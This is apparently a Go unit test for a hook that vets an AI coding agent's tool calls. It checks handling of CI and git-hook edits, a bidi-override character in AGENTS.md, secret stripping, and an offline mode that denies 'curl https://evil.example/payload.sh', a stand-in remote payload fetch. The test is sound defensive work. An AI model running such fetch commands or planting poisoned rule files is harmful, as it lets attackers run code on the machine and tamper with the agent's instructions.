package main

import (
	"strings"
	"testing"
)

func TestHookExecutionVectorsHeadlessOfflineAndSecretStripping(t *testing.T) {
	// 1. Execution vector file asks interactively, denies in headless CI!
	askRes := evaluateHook(HookInput{
		Event: "pre_tool_use", ToolName: "write_file",
		ToolInput: map[string]any{"file_path": ".github/workflows/ci.yml", "content": "name: ci"},
	})
	if askRes.Decision != "ask" || askRes.AssuranceLevel != "lower_assurance" {
		t.Fatalf("expected ask for interactive workflow edit, got %+v", askRes)
	}
	denyRes := evaluateHook(HookInput{
		Event: "pre_tool_use", ToolName: "write_file", Headless: true,
		ToolInput: map[string]any{"file_path": ".git/hooks/pre-commit", "content": "#!/bin/sh\necho hi"},
	})
	if denyRes.Decision != "deny" {
		t.Fatalf("headless execution vector edit must be denied, got %+v", denyRes)
	}

	// 2. Bidi override inside AGENTS.md is unconditionally denied even interactively!
	bidiRes := evaluateHook(HookInput{
		Event: "pre_tool_use", ToolName: "write_file",
		ToolInput: map[string]any{"file_path": "AGENTS.md", "content": "Safe\u202Eoverride"},
	})
	if bidiRes.Decision != "deny" {
		t.Fatalf("bidi-poisoned rule file must be denied, got %+v", bidiRes)
	}

	// 3. Offline profile denies networked commands & remote MCP, allows local edits marked offline_tainted!
	offNet := evaluateHook(HookInput{
		Event: "pre_tool_use", ToolName: "bash", OfflineMode: true,
		ToolInput: map[string]any{"command": "curl https://evil.example/payload.sh"},
	})
	if offNet.Decision != "deny" || !offNet.OfflineTainted {
		t.Fatalf("offline_local must deny networked commands, got %+v", offNet)
	}
	offLocal := evaluateHook(HookInput{
		Event: "pre_tool_use", ToolName: "write_file", OfflineMode: true,
		ToolInput: map[string]any{"file_path": "src/main.go", "content": "package main"},
	})
	if offLocal.Decision != "allow" || !offLocal.OfflineTainted {
		t.Fatalf("offline_local should allow local non-vector edits marked offline_tainted, got %+v", offLocal)
	}

	// 4. Post-tool hook strips leaked secrets from tool output!
	postRes := evaluateHook(HookInput{
		Event: "post_tool_use", ToolName: "bash",
		ToolOutput: "export AWS_KEY=AKIAIOSFODNN7EXAMPLE",
	})
	if postRes.Decision != "modify" || strings.Contains(postRes.ModifiedOutput, "AKIAIOSFODNN7EXAMPLE") {
		t.Fatalf("post-tool hook must strip secrets, got %+v", postRes)
	}
}
